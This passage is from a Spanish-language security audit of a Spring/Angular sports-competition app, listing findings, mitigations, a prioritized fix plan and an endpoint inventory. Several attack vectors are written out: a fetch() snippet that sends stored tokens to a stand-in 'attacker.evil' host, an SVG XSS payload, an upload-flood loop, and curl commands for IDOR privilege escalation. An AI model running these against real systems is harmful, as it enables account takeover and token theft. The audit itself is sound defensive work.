// EquipoDetalleDTO sin codigoInvitacion (público para cualquier miembro/visitante).
// EquipoAdminDetalleDTO con codigoInvitacion (solo si puedeGestionarPlantilla).
```
O en el service:
```java
@Transactional(readOnly = true)
public EquipoDetalleDTO obtenerPorIdDetalle(Long id, Authentication auth) {
    Equipo equipo = equipoRepository.findByIdWithJugadores(id)
            .orElseThrow(...);
    EquipoDetalleDTO dto = equipoMapper.toDetalleDTO(equipo);
    if (!rbacService.puedeGestionarPlantilla(id, auth)) {
        dto.setCodigoInvitacion(null);
    }
    return dto;
}
```

**Esfuerzo:** S
**Riesgo de regresión:** Bajo (verificar que el frontend solo lo muestra cuando viene non-null, lo cual ya hace).

---

### S-13 🟠 Alto — `DELETE /usuarios/{id}` sin auth permite DoS contra admin
**Categoría:** ya cubierto en S-1, lo destaco por impacto operacional propio.
**Ubicación:** `UsuarioController.java:86`

**Descripción/Vector:** Ya en S-1.
**Impacto adicional:** desactivar al admin del sistema bloquea administración global hasta restablecimiento manual en BD.
**Mitigación:** misma que S-1 (`@PreAuthorize`). Adicionalmente: prohibir que un usuario se elimine a sí mismo si es el último admin del sistema.
**Esfuerzo:** XS extra sobre S-1.

---

### S-14 🟠 Alto — `ImagenController.upload` sin scope de usuario y sin cuota
**Categoría:** OWASP API4 (Unrestricted Resource Consumption) + API10 (Unsafe Consumption of APIs externas)
**Ubicación:** `controller/ImagenController.java:56` + `service/CloudinaryService.java:68`

**Descripción:**
Cualquier autenticado puede subir hasta 5MB por request a Cloudinary. **No hay límite por usuario, ni por hora, ni magic-byte verification** (solo content-type, que es trivial de falsificar). Riesgos:
1. **Agotar la cuota gratuita de Cloudinary** (25GB storage / 25GB bandwidth mes) → DoS económico.
2. Subir contenido ilegal/embarazoso usando la cuenta Cloudinary del proyecto (responsabilidad legal).
3. **Content-type spoofing:** un atacante envía `Content-Type: image/jpeg` con bytes de un PDF / EXE / SVG con `<script>`. CloudinaryService confía en el content-type sin verificar magic bytes.
4. Las URLs resultantes son públicas y permanentes — sin posibilidad de borrado en cascada cuando el usuario se da de baja.

**Vector de ataque (DoS económico):**
```bash
# 1000 uploads de imagen 5MB = 5GB en una hora
for i in $(seq 1 1000); do
  curl -X POST -H "Authorization: Bearer <jwt>" \
       -F "file=@huge.jpg;type=image/jpeg" \
       -F "folder=misc" \
       https://api.compapptition.com/imagenes/upload &
done
```

**Vector de ataque (SVG XSS — si se renderiza en algún lado con `<img>` directo, normalmente no, pero `<embed>` o `<iframe>` sí):**
```bash
curl -X POST -H "Authorization: Bearer <jwt>" \
     -F "file=@xss.svg;type=image/png" \
     -F "folder=escudos" \
     https://api.compapptition.com/imagenes/upload
# xss.svg contiene <svg onload="alert(document.cookie)">
```
Cloudinary trata el SVG como imagen y devuelve URL `secure_url`. Si la URL termina en `.svg` y se sirve con `Content-Type: image/svg+xml`, abrirla directamente ejecuta JS.

**Mitigación:**
1. **Rate-limit per-user:** Bucket4j 20 uploads/hora por `userId`.
2. **Magic byte check** con Apache Tika o `java.nio.file.Files.probeContentType`:
```java
import org.apache.tika.Tika;
private static final Tika TIKA = new Tika();
private void validar(MultipartFile file) {
    ...
    String detected = TIKA.detect(file.getBytes());
    if (!CONTENT_TYPES_PERMITIDOS.contains(detected.toLowerCase())) {
        throw new BadRequestException("Magic bytes no coinciden con tipo permitido");
    }
}
```
3. **Eliminar SVG de la whitelist** (o si se necesita, sanitizar con SVGSanitizer).
4. **Trackear public_id en BD** (nuevo campo `Equipo.escudoCloudinaryPublicId`) y borrar al actualizar / eliminar el equipo.
5. **Reducir tamaño máximo a 2MB** (un escudo no necesita más).

**Esfuerzo:** M (1d)
**Riesgo de regresión:** Bajo.

---

### S-15 🟠 Alto — `CalendarioController` (generar / generar playoff) sin RBAC
**Categoría:** OWASP API5 (BFLA)
**Ubicación:** `controller/CalendarioController.java:38, 56`

**Descripción:**
Ningún `@PreAuthorize` y ninguna validación en `CalendarioService`. Cualquier autenticado puede:
- `POST /competiciones/{id}/calendario` → genera calendario nuevo de cualquier competición. Si ya tenía calendario, sobreescribirlo (depende del service, hay que mirar) → destruye eventos pasados.
- `POST /competiciones/{id}/calendario/playoff` → genera bracket playoff nuevo, alterando la fase eliminatoria.

**Vector de ataque:**
```bash
# Para una competición de otro admin, generar calendario fresh borrando lo previo:
curl -X POST -H "Authorization: Bearer <jwt>" \
     -H "Content-Type: application/json" \
     -d '{"fechaInicio":"2030-01-01","diasJornada":7}' \
     https://api.compapptition.com/competiciones/42/calendario
```

**Impacto:** Integridad (alto). Sabotaje de competiciones de otros admins.
**Probabilidad:** Alta una vez identificado el endpoint.

**Mitigación:**
```java
@PostMapping
@PreAuthorize("@rbacService.isAdminCompeticion(#competicionId, authentication)")
public ResponseEntity<List<EventoDetalleDTO>> generar(...) { ... }

@PostMapping("/playoff")
@PreAuthorize("@rbacService.isAdminCompeticion(#competicionId, authentication)")
public ResponseEntity<List<EventoDetalleDTO>> generarPlayoff(...) { ... }
```

**Esfuerzo:** XS
**Riesgo de regresión:** Mínimo.

---

### S-16 🟠 Alto — Endpoints que toman `usuarioId` como `@RequestParam` (no del JWT) en operaciones sensibles
**Categoría:** OWASP API5 (BFLA) — variante de "Confused Deputy"
**Ubicación:** `CompeticionController.java:117, 130, 146, 180, 196, 217, 237, 282, 302, 362`, `EquipoController.java:81, 92, 105`, `InvitacionController.java:62, 74, 101, 116`

**Descripción:**
Múltiples endpoints aceptan `@RequestParam Long usuarioId` y lo pasan al service sin verificar que coincida con el del JWT. En algunos sí está protegido por `@PreAuthorize` arriba (p.ej. `eliminar` valida `isAdminCompeticion`), pero entonces el `usuarioId` que llega al service es ignorable / puede mentir, lo cual:
- **Pollute el log de auditoría:** si el service registra `userId = parametro`, el atacante puede dejar acciones a nombre de la víctima. He confirmado en `LogService.registrar` (l. 65-79) que el log usa `SecurityContextHolder.getContext().getAuthentication()`, lo cual es correcto. Bien.
- **Pero `competicionService.actualizar(id, request, usuarioId)` (controller l. 181) usa el `usuarioId` del query para algo (probablemente para registrar el editor)** — y si ese `usuarioId` no coincide con el principal, se atribuye la acción a otro.
- **`invitaciones/pendientes?usuarioId=X` y `/enviadas?usuarioId=X`:** sin chequeo, leen invitaciones de cualquier usuario. **IDOR confirmado.**
- **`equipos/mis-equipos/manager?id=X`** y similares: idem, leen equipos de cualquier usuario.

**Vector de ataque:**
```bash
# Atacante como "alice" lee las invitaciones pendientes de "mario":
curl -H "Authorization: Bearer <jwt-alice>" \
     "https://api.compapptition.com/invitaciones/pendientes?usuarioId=1"
# Devuelve invitaciones de Mario con tokens UUID que el atacante puede aceptar
```

¡Y los tokens de invitación son aceptables sin más comprobación! ¡Si un atacante consigue el token UUID de una invitación pendiente de otra persona, puede aceptarla en su nombre desde el endpoint público `PUT /invitaciones/{token}/aceptar?usuarioId=X` — el `usuarioId` también es trusted ahí!

**Vector de ataque (escalada a admin de competición):**
```bash
# 1. Listar invitaciones pendientes ajenas:
curl -H "Authorization: Bearer <jwt-atacante>" \
     "https://api.compapptition.com/invitaciones/pendientes?usuarioId=<id-victima>" \
  | jq '.[].token'  # Captura un token "ADMIN_COMPETICION"

# 2. Acepta la invitación pero asociándola a SU PROPIO usuarioId:
curl -X PUT -H "Authorization: Bearer <jwt-atacante>" \
     "https://api.compapptition.com/invitaciones/<token-robado>/aceptar?usuarioId=<id-atacante>"

# 3. Ahora el atacante es ADMIN_COMPETICION de una competición ajena.
```
**Esto es escalada vertical de privilegios devastadora.**

**Mitigación:**
1. Reemplazar todos los `@RequestParam Long usuarioId` por `@AuthenticationPrincipal CustomUserDetails userDetails` y derivar `userDetails.getId()`. **Patrón uniforme en todos los controllers.**
2. Para listados "mis-X", el endpoint debe leer del JWT, no del query.
3. Para `invitaciones/{token}/aceptar`, el `usuarioId` debe venir SIEMPRE del JWT y validarse que coincide con el destinatario de la invitación (email/username de la invitación → resolver al usuarioId actual).
4. Auditar `InvitacionService.aceptarPorToken` para confirmar que valida que el `usuarioId` coincide con el destinatario (probablemente sí, por el mensaje "invitación destinada a otro usuario", pero hay que confirmarlo).

```java
@PutMapping("/{token}/aceptar")
@PreAuthorize("isAuthenticated()")
public ResponseEntity<InvitacionDetalleDTO> aceptar(
        @PathVariable String token,
        @AuthenticationPrincipal CustomUserDetails userDetails) {
    return ResponseEntity.ok(invitacionService.aceptarPorToken(token, userDetails.getId()));
}
```

**Esfuerzo:** L (revisar ~15 endpoints)
**Riesgo de regresión:** Medio-alto — el frontend pasa hoy `usuarioId`; ajustar para que ya no haga falta.

---

### S-17 🟡 Medio — Refresh token guardado en localStorage (anula la cookie HttpOnly)
**Categoría:** OWASP API2
**Ubicación:** `front-web/src/app/core/services/auth.service.ts:145, 53`

**Descripción:**
El backend ya emite el refresh token como cookie `HttpOnly Secure` (correcto). Pero el frontend además lo guarda en `localStorage` (`REFRESH_TOKEN_KEY`) y lo envía explícitamente en el body `{refreshToken}` en `/auth/refresh`. Resultado: **cualquier XSS roba el refresh token y obtiene 7 días de sesión sin trazabilidad**, incluso aunque la cookie HttpOnly esté correctamente configurada.

```typescript
// auth.service.ts:50-54
refreshToken(): Observable<AuthResponse> {
    const refreshToken = this.getRefreshToken();        // <-- localStorage
    return this.http
      .post<AuthResponse>(`${this.API_URL}/refresh`, { refreshToken })  // <-- en body
      ...
}
```

**Vector de ataque (XSS hipotético):**
```js
// Inyectado vía cualquier vector XSS futuro:
fetch('https://attacker.evil/exfil', {
  method: 'POST',
  body: JSON.stringify({
    access: localStorage.getItem('access_token'),
    refresh: localStorage.getItem('refresh_token'),
    user: localStorage.getItem('user')
  })
});
```

**Mitigación:**
1. Eliminar `localStorage.setItem(REFRESH_TOKEN_KEY, ...)` por completo. El backend ya envía la cookie, basta `withCredentials: true` en el call de refresh.
2. Idealmente mover **también** el access token a cookie HttpOnly (S-8).
3. Si se mantiene access en localStorage por la simplicidad del interceptor, al menos el refresh **debe estar solo en cookie**.

```typescript
// Cambio en AuthService:
refreshToken(): Observable<AuthResponse> {
    return this.http
      .post<AuthResponse>(`${this.API_URL}/refresh`, {}, { withCredentials: true })
      .pipe(...);
}
private handleAuthResponse(response: AuthResponse): void {
    localStorage.setItem(this.TOKEN_KEY, response.accessToken);
    // ELIMINAR: localStorage.setItem(this.REFRESH_TOKEN_KEY, response.refreshToken);
    ...
}
```

**Esfuerzo:** S
**Riesgo de regresión:** Bajo (verificar que el browser envía la cookie en el call de refresh — CORS allowCredentials ya está OK).

---

### S-18 🟡 Medio — Política de password permite 6 chars, sin requisitos de complejidad
**Categoría:** OWASP API2 / Password policy
**Ubicación:** `dto/auth/RegistroRequest.java:32` (`@Size(min = 6, max = 100)`) + `ResetPasswordRequest.java:26`

**Descripción:**
Mínimo 6 caracteres. Sin exigencia de mayúsculas, dígitos, símbolos, ni longitud razonable. NIST SP 800-63B recomienda mínimo 8 chars con verificación contra diccionarios conocidos. Combinado con S-11 (sin rate limit en login) → brute force trivial.

**Mitigación:**
```java
@Size(min = 12, max = 100, message = "La contraseña debe tener al menos 12 caracteres")
@Pattern(regexp = "^(?=.*[A-Z])(?=.*[a-z])(?=.*\\d).+$",
         message = "La contraseña debe contener mayúscula, minúscula y dígito")
private String password;
```
Adicional: integrar haveibeenpwned.com k-anonymity API o lista local de top-10000 passwords.

**Esfuerzo:** S
**Riesgo de regresión:** Comunicar a los usuarios existentes (forzar cambio en próximo login).

---

### S-19 🟡 Medio — Mensajes de error en `/auth/registro` permiten enumeración de usuarios
**Categoría:** OWASP API3 (BOPLA — info disclosure)
**Ubicación:** `service/AuthService.java:66-71`

**Descripción:**
```java
if (usuarioRepository.existsByUsername(request.getUsername())) {
    throw new BadRequestException("El nombre de usuario ya está en uso");
}
if (usuarioRepository.existsByEmail(request.getEmail())) {
    throw new BadRequestException("El email ya está registrado");
}
```
Permite a un atacante enumerar emails y usernames registrados. Es el **mismo problema** que `recuperarPassword` evita (l. 208-211 con respuesta genérica), pero al registrarse no se aplica.

**Vector de ataque:**
```bash
# ¿Está mario@gmail.com registrado?
curl -X POST -d '{"username":"x_random","email":"mario@gmail.com","password":"abcdef"}' \
     https://api.compapptition.com/auth/registro
# Si responde "El email ya está registrado" -> sí.
```

**Mitigación:** Difícil compatibilizar UX (el usuario quiere saber por qué no puede registrarse). Opciones:
1. Mensaje genérico "No se ha podido completar el registro" + flujo "¿Olvidaste tu contraseña?" en la pantalla.
2. Si se mantiene mensaje específico, **rate-limitar agresivamente `/auth/registro` por IP** (S-11).

**Esfuerzo:** S
**Riesgo de regresión:** UX (validar con Mario qué prefiere).

---

### S-20 🟡 Medio — Cookie `refresh_token` sin atributo `SameSite`
**Categoría:** OWASP API8 / CSRF defense in depth
**Ubicación:** `controller/AuthController.java:158-163`

**Descripción:**
La cookie usa `setHttpOnly(true)`, `setSecure(true)`, pero **NO setea `SameSite`**. Sin `SameSite`, los navegadores modernos (Chrome) la tratan como `Lax` por defecto. Lax permite envío en navegación top-level GET de otro origen — generalmente seguro para refresh tokens, pero no es la postura más estricta.

Con `withCredentials: true` + CORS `allowCredentials` habilitados, tendría sentido `SameSite=Strict` o al menos `SameSite=Lax` explícito.

**Mitigación:**
Spring 6 introduce `ResponseCookie` para SameSite:
```java
ResponseCookie cookie = ResponseCookie.from("refresh_token", refreshToken)
        .httpOnly(true)
        .secure(true)
        .path("/")
        .maxAge(refreshTokenExpiration / 1000)
        .sameSite("Strict")
        .build();
response.addHeader(HttpHeaders.SET_COOKIE, cookie.toString());
```
Si SSE/cross-origin requiere `Lax`, usarlo explícito (no por defecto del browser).

**Esfuerzo:** XS
**Riesgo de regresión:** Bajo — comprobar que el call de refresh sigue funcionando cross-origin si frontend está en otro dominio.

---

### S-21 🟡 Medio — `hs_err_pidXXXXX.log` y `replay_pidXXXXX.log` en raíz del proyecto
**Categoría:** OWASP API8 / API9
**Ubicación:** `Desktop/compapptition/api/hs_err_pid1736.log`, `hs_err_pid45092.log`, `replay_pid45092.log`

**Descripción:**
Los `hs_err` son volcados de la JVM ante crash; contienen rutas absolutas del filesystem, versiones de software y a veces stack frames sensibles. Gitignore cubre `*.log`, así que no están versionados, pero quedan en disco y aparecen en ZIPs/screenshots/IDE-share. Revisar y eliminar.

**Mitigación:**
```bash
rm Desktop/compapptition/api/hs_err_pid*.log Desktop/compapptition/api/replay_pid*.log
```
Y si se observan crashes de la JVM con frecuencia, investigar la causa (el contenido del fichero indica `out of memory` — pool de conexiones / heap pequeño).

**Esfuerzo:** XS
**Riesgo de regresión:** Ninguno.

---

### S-22 🟡 Medio — CORS `allowedOriginPatterns: localhost:*` en producción + `setAllowCredentials(true)`
**Categoría:** OWASP API8
**Ubicación:** `config/SecurityConfig.java:92` + `CorsConfig.java:27`

**Descripción:**
```java
configuration.setAllowedOriginPatterns(List.of("http://localhost:*", frontendUrl));
```
y en `CorsConfig`:
```java
if (origin != null && origin.startsWith("http://localhost"))
```
Permite cualquier origen `http://localhost:*` con credenciales. En producción esto no es directamente explotable porque un atacante remoto no puede levantar nada en el localhost del usuario, pero:
- Una herramienta local maliciosa (extensión de Chrome, dev tool de otra app que escuche en localhost) podría hacer requests con credenciales.
- Combinado con S-1 IDOR, un usuario que abra accidentalmente otra app local mientras tiene la sesión abierta filtraría la cookie.

`frontendUrl` se inyecta desde `app.frontend-url=${FRONTEND_URL}` (`http://localhost:4200` en dev, `https://api.compapptition.com` en prod-config — pero la URL de **frontend** prod no aparece en `.env`, solo `http://localhost:4200`). Validar que en producción esté el dominio correcto.

**Mitigación:**
```java
// SecurityConfig.java - en perfil prod:
configuration.setAllowedOrigins(List.of("https://www.compapptition.com")); // exacto, sin patterns
configuration.setAllowedOriginPatterns(List.of()); // vacío

// CorsConfig.java - retirar la regla "startsWith http://localhost" en prod o eliminar el filtro
// (SecurityConfig.corsConfigurationSource() ya cubre la lógica).
```
También considerar eliminar `CorsConfig.java`: duplicada con la cors() en SecurityConfig — riesgo de inconsistencia.

**Esfuerzo:** S
**Riesgo de regresión:** Verificar que el frontend prod se sirve desde el dominio configurado.

---

### S-23 🟡 Medio — `JwtAuthenticatorFilter` swallow exceptions con log genérico
**Categoría:** OWASP API2
**Ubicación:** `config/JwtAuthenticatorFilter.java:101-103`

**Descripción:**
```java
} catch (Exception e) {
    logger.error("Cannot set user authentication: " + e.getMessage());
}
```
Captura cualquier excepción (incluyendo firma inválida, token expirado malformado) y deja pasar la petición sin autenticación. Spring Security la rechazará con 401 después al evaluar `anyRequest().authenticated()`, así que el efecto neto es OK, **pero**:
- Concatenar `e.getMessage()` con `+` evita que SLF4J formatee parámetros — pierdes stack trace si lo activas.
- Ante token con firma alterada por atacante, no se diferencia de "sin token". No hay forma de detectar/alertar campañas de fuzzing.

**Mitigación:**
```java
} catch (ExpiredJwtException e) {
    logger.debug("JWT expirado: {}", e.getMessage());
} catch (SecurityException | MalformedJwtException e) {
    logger.warn("JWT con firma inválida (potencial ataque): IP={} userAgent={}",
                request.getRemoteAddr(), request.getHeader("User-Agent"));
} catch (Exception e) {
    logger.error("Error inesperado validando JWT", e);   // con stack trace
}
```

**Esfuerzo:** XS
**Riesgo de regresión:** Mínimo.

---

### S-24 🟡 Medio — Sin lockout tras intentos de login fallidos
**Categoría:** OWASP API2 / API6
**Ubicación:** `service/AuthService.java:101-122`

**Descripción:**
`authenticationManager.authenticate(...)` lanza excepción si la contraseña no coincide, pero no incrementa contador alguno ni bloquea la cuenta. Combinado con S-11 (sin rate-limit) y S-18 (passwords débiles permitidas), el brute force es trivial.

**Mitigación:**
1. Añadir campo `intentosFallidos` y `bloqueadoHasta` en `Usuario`.
2. Tras 5 intentos fallidos en 15 min, bloquear 30 min y notificar al usuario por email.
3. Usar Spring Security `LockedException` en `loadUserByUsername` o en `AuthenticationProvider`.

**Esfuerzo:** M
**Riesgo de regresión:** Tests adicionales.

---

### S-25 🔵 Defensa en profundidad — Faltan headers de seguridad HTTP
**Categoría:** OWASP API8

**Descripción:**
No se configura `Strict-Transport-Security`, `X-Content-Type-Options`, `X-Frame-Options`, `Content-Security-Policy`, `Referrer-Policy`. Spring Security añade algunos por defecto cuando se usa `formLogin`/`httpBasic`, pero al estar el chain en modo STATELESS / JWT, conviene declararlos explícitamente:

```java
http.headers(h -> h
    .frameOptions(f -> f.deny())
    .contentTypeOptions(Customizer.withDefaults())
    .httpStrictTransportSecurity(hsts -> hsts
        .includeSubDomains(true)
        .maxAgeInSeconds(31536000))
    .referrerPolicy(rp -> rp.policy(ReferrerPolicy.STRICT_ORIGIN_WHEN_CROSS_ORIGIN))
);
```

**Esfuerzo:** S
**Riesgo de regresión:** Mínimo si no usas iframes.

---

### S-26 🔵 Defensa en profundidad — `login` no rota refresh tokens previos del usuario
**Categoría:** OWASP API2 / Token hygiene
**Ubicación:** `service/AuthService.java:101-122`

**Descripción:**
En `login`, `crearRefreshToken(usuario)` añade uno nuevo, pero **no revoca los previos del mismo usuario**. Si una víctima tenía un refresh comprometido, el atacante sigue pudiendo refrescar tokens en paralelo. La política recomendada es "un refresh token activo por sesión" o al menos "limpiar al hacer nuevo login".

**Mitigación:**
```java
// Antes de crearRefreshToken en login:
refreshTokenRepository.revocarTodosPorUsuario(usuario);
```

**Esfuerzo:** XS
**Riesgo de regresión:** Si el usuario tiene varias pestañas/dispositivos, el login en uno cierra el resto — UX a discutir.

---

### S-27 🔵 Defensa en profundidad — Cambio de email no exige re-verificación
**Categoría:** Account integrity
**Ubicación:** `service/UsuarioService.java:84-104`

**Descripción:**
`actualizar` permite cambiar email solo verificando que el nuevo no esté en uso. No envía email de confirmación al nuevo address, no avisa al antiguo. Combinado con S-1 (cualquier autenticado puede actualizar email ajeno), un atacante toma la cuenta cambiando email + reset.

**Mitigación:**
1. Cubierto principalmente por S-1 (`@PreAuthorize`).
2. Adicional: enviar email de confirmación al nuevo address con link de verificación; aplicar el cambio solo tras click.
3. Notificar al email antiguo del cambio.

**Esfuerzo:** M
**Riesgo de regresión:** UX importante, validar.

---

### S-28 🔵 Defensa en profundidad — Sin Content-Security-Policy en frontend
**Categoría:** XSS defense
**Ubicación:** `Desktop/compapptition/front-web/src/index.html` (no inspeccionado en detalle)

**Descripción:**
El frontend no parece usar `[innerHTML]` ni `bypassSecurityTrust*` (he validado con grep — sin matches), pero conviene cinturón + tirantes. Una CSP agresiva limita XSS aunque alguien meta `[innerHTML]` sin querer en futuro:

```
Content-Security-Policy:
  default-src 'self';
  img-src 'self' https://res.cloudinary.com data:;
  connect-src 'self' https://api.compapptition.com;
  script-src 'self';
  style-src 'self' 'unsafe-inline';
  frame-ancestors 'none';
  base-uri 'self';
```

**Esfuerzo:** S (configurar en nginx/CDN o en `<meta>` tag)
**Riesgo de regresión:** Probar todas las páginas (Cloudinary widgets, FullCalendar a veces inyecta inline styles).

---

### S-29 🔵 Defensa en profundidad — `UsuarioDTO` expone `esAdminSistema` y `email` sin necesidad
**Categoría:** OWASP API3 (BOPLA)
**Ubicación:** `dto/usuario/UsuarioDTO.java`

**Descripción:**
`UsuarioDTO` siempre incluye `email` y `esAdminSistema`. Ambos están bien para el endpoint "yo mismo" (`GET /me`) pero filtrados a otros usuarios:
- `email` → vector de phishing dirigido.
- `esAdminSistema` → ayuda al atacante a priorizar objetivos.

**Mitigación:** Crear `UsuarioPublicDTO` (id, username, nombre) para listados/relaciones y reservar `UsuarioDTO` (con email/admin) para el propietario o admin de sistema.

**Esfuerzo:** S
**Riesgo de regresión:** Frontend puede romper si lee email de otros usuarios — verificar.

---

### S-30 🔵 Defensa en profundidad — Logging level DEBUG en `application.properties`
**Categoría:** OWASP API8

**Descripción:**
```
logging.level.com.compapptition.api=DEBUG
logging.level.org.springframework.security=DEBUG
```
DEBUG puede filtrar headers (Authorization parcial), parámetros de requests, datos de seguridad. En producción debería ser `INFO` o `WARN`.

**Mitigación:** Ya cubierta por S-9 (perfiles dev/prod).
**Esfuerzo:** XS
**Riesgo de regresión:** Mínimo.

---

## Plan de acción priorizado

### Antes de abrir a usuarios reales — BLOQUEANTES
1. **S-2** — Rotar `JWT_SECRET` y password BD; mover `.env` fuera del repo; verificar git history no contiene `.env` previo.
2. **S-1, S-3** — Añadir `@PreAuthorize` en TODO `UsuarioController` y revocar refresh tokens al cambiar password.
3. **S-4** — `@PreAuthorize` en `EquipoController.actualizar/eliminar`.
4. **S-5** — `@PreAuthorize` en `EquipoController.asignarManager`.
5. **S-7** — `@PreAuthorize hasRole('ADMIN_SISTEMA')` en `LogController.obtenerPorEntidad`.
6. **S-15** — `@PreAuthorize` en `CalendarioController` (ambos endpoints).
7. **S-16** — Reemplazar `@RequestParam usuarioId` por `@AuthenticationPrincipal` en TODOS los endpoints listados; **especialmente en `/invitaciones/{token}/aceptar`** (escalada de privilegios).
8. **S-12** — Filtrar `codigoInvitacion` en mapper si no `puedeGestionarPlantilla`.
9. **S-9, S-10** — Crear perfil `prod` con `ddl-auto=validate`, `show-sql=false`, sin DevTools.
10. **S-11** — Rate limit mínimo en `/auth/login`, `/auth/registro`, `/auth/recuperar-password`, `/equipos/codigo/{codigo}` (Bucket4j memoria, suficiente para MVP).

### Importante — Antes de pruebas con usuarios sensibles
11. **S-8** — Migrar SSE a cookie HttpOnly (eliminar `?token=`).
12. **S-14** — Magic byte check + rate limit + reducir tamaño max en `ImagenController`.
13. **S-17** — Eliminar refresh token de localStorage; usar exclusivamente cookie HttpOnly.
14. **S-18, S-24** — Política de password fuerte + lockout.
15. **S-6** — Auditar GETs detalle de cara a IDOR/BOPLA.
16. **S-20** — `SameSite=Strict` en cookies.
17. **S-22** — CORS exacto en producción.

### Defensa en profundidad — Iteraciones posteriores
18. **S-19** — Enumeración en registro.
19. **S-21** — Limpiar `hs_err`.
20. **S-23** — Mejor logging de JWT inválido.
21. **S-25, S-28** — Headers de seguridad + CSP.
22. **S-26, S-27, S-29, S-30** — Resto.

---

## Apéndice A — Endpoints inventariados (con foco en autenticación / RBAC / validación)

| Ruta | Método | Auth | RBAC actual | Validación entrada | Paginación | Hallazgo |
|---|---|---|---|---|---|---|
| `/auth/registro` | POST | Anónimo | — | `@Valid RegistroRequest` (size, email) | — | S-11 sin rate limit, S-18 password débil, S-19 enum |
| `/auth/login` | POST | Anónimo | — | `@Valid LoginRequest` | — | S-11, S-24, S-26 |
| `/auth/refresh` | POST | Anónimo (cookie) | — | refresh from body or cookie | — | OK (rotación correcta) |
| `/auth/logout` | POST | Anónimo (cookie) | — | — | — | OK |
| `/auth/recuperar-password` | POST | Anónimo | — | `@Valid` email | — | S-11 |
| `/auth/reset-password` | POST | Anónimo | — | `@Valid` size 6 | — | S-11, S-18 |
| `/usuarios/{id}` | GET | auth | **ninguno** | path Long | — | **S-1, S-6** |
| `/usuarios/buscar` | GET | auth | **ninguno** | RequestParam | — | **S-1** (enum users) |
| `/usuarios/{id}` | PUT | auth | **ninguno** | `@Valid UsuarioUpdateRequest` | — | **S-1** |
| `/usuarios/{id}/cambiar-password` | POST | auth | **ninguno** | `@Valid` | — | **S-1, S-3** |
| `/usuarios/{id}` | DELETE | auth | **ninguno** | path | — | **S-1, S-13** |
| `/competiciones/publicas/simple` | GET | auth | — | — | sí | OK |
| `/competiciones/publicas/buscar` | GET | auth | — | RequestParam search | sí | OK |
| `/competiciones/{id}/simple/info/detalle` | GET | auth | ninguno | — | — | S-6 (info pública aceptable) |
| `/competiciones/mis-competiciones/*` | GET | auth | **ninguno** | `@RequestParam usuarioId` | — | **S-16** |
| `/competiciones` | POST | auth | OK (usa principal) | `@Valid` | — | OK |
| `/competiciones/{id}` | PUT | auth | **ninguno** | `@Valid` + RequestParam usuarioId | — | **S-16** |
| `/competiciones/{id}` | DELETE | auth | `isAdminCompeticion` | RequestParam usuarioId | — | OK pero S-16 (usuarioId redundante) |
| `/competiciones/{id}/estado` | PATCH | auth | `isAdminCompeticion` | RequestParam estado, usuarioId | — | OK / S-16 |
| `/competiciones/{id}/temporada` | POST | auth | `isAdminCompeticion` | RequestParam | — | OK / S-16 |
| `/competiciones/{id}/equipos/{equipoId}` | POST | auth | `isAdminCompeticion` | RequestParam usuarioId | — | OK / S-16 |
| `/competiciones/{id}/equipos/{equipoId}` | DELETE | auth | `isAdminCompeticion` | RequestParam usuarioId | — | OK / S-16 |
| `/competiciones/{competicionId}/jugadores/buscar` | GET | auth | `isMiembroCompeticion` | search | sí | OK |
| `/competiciones/{id}/usuarios` | GET | auth | `isAdminCompeticion` | — | — | OK |
| `/competiciones/{id}/usuarios/{usuarioId}` | DELETE | auth | `isAdminCompeticion` | RequestParam solicitanteId | — | OK / S-16 |
| `/equipos` | GET | auth | — | search, soloPublicos | sí | OK |
| `/equipos/codigo/{codigo}` | GET | auth | — | path | — | S-11 (sin rate-limit, enum) |
| `/equipos/mis-equipos/*` | GET | auth | **ninguno** | RequestParam id | — | **S-16** |
| `/equipos/{id}/simple` | GET | auth | ninguno | — | — | S-6 (low) |
| `/equipos/{id}/detalle` | GET | auth | ninguno | — | — | **S-6 + S-12** |
| `/equipos` | POST | auth | OK (principal) | `@Valid` | — | OK |
| `/equipos/{id}` | PUT | auth | **ninguno** | `@Valid` | — | **S-4** |
| `/equipos/{id}` | DELETE | auth | **ninguno** | — | — | **S-4** |
| `/equipos/{id}/jugadores-(simple\|detalle)` | GET | auth | ninguno | — | — | S-6 (medio) |
| `/equipos/{equipoId}/jugadores` | POST | auth | `puedeCrearJugadorEnEquipo` | `@Valid` | — | OK |
| `/equipos/{id}/jugadores/{jugadorId}` | POST | auth | `puedeGestionarPlantilla` | RequestParam dorsal | — | OK |
| `/equipos/{id}/jugadores/{jugadorId}` | DELETE | auth | `puedeGestionarPlantilla` | — | — | OK |
| `/equipos/{id}/jugadores/{jugadorId}/dorsal` | PATCH | auth | `puedeGestionarPlantilla` | RequestParam | — | OK |
| `/equipos/{id}/codigo-invitacion/regenerar` | POST | auth | `puedeGestionarPlantilla` | — | — | OK |
| `/equipos/{id}/managers` | POST | auth | **ninguno** | RequestParam | — | **S-5** |
| `/jugadores/buscar` | GET | auth | `ADMIN_SISTEMA` | search | sí | OK |
| `/jugadores/(simple\|detalle)/{id}` | GET | auth | ninguno | — | — | S-6 |
| `/jugadores` | POST | auth | `ADMIN_SISTEMA` | `@Valid` | — | OK |
| `/jugadores/{id}` | PUT | auth | **ninguno** | `@Valid` | — | **BFLA medio** (no marcado como hallazgo separado, cubre S-4 patrón) |
| `/jugadores/{id}` | DELETE | auth | `puedeEliminarJugador` | — | — | OK |
| `/jugadores/{id}/vincular/{usuarioId}` | POST | auth | `ADMIN_SISTEMA` | — | — | OK |
| `/competiciones/{competicionId}/eventos/*` | GET | auth | ninguno | — | — | S-6 (low) |
| `/competiciones/{competicionId}/eventos` | POST | auth | `isAdminCompeticion` | `@Valid` | — | OK |
| `/competiciones/{competicionId}/eventos/{id}/resultado` | POST | auth | `isAdminOrArbitroCompeticion` | `@Valid` | — | OK |
| `/competiciones/{competicionId}/eventos/{id}` | PUT/DELETE/PATCH estado | auth | `isAdminCompeticion` | `@Valid` | — | OK |
| `/competiciones/{competicionId}/eventos/{id}/estadisticas` | POST/DELETE | auth | `isAdminOrArbitroCompeticion` | `@Valid` | — | OK |
| `/competiciones/{competicionId}/calendario` | POST | auth | **ninguno** | `@Valid` | — | **S-15** |
| `/competiciones/{competicionId}/calendario/playoff` | POST | auth | **ninguno** | `@Valid` | — | **S-15** |
| `/clasificaciones/competicion(simple\|detalle)/...` | GET | auth | ninguno | — | — | OK (clasificación pública lógicamente) |
| `/clasificaciones/competicion/{competicionId}/recalcular` | POST | auth | **ninguno** | — | — | **S-15 (mismo patrón)** |
| `/deportes` | GET | público | — | — | — | OK |
| `/deportes/{id}/(estadisticas)` | GET | público | — | — | — | OK |
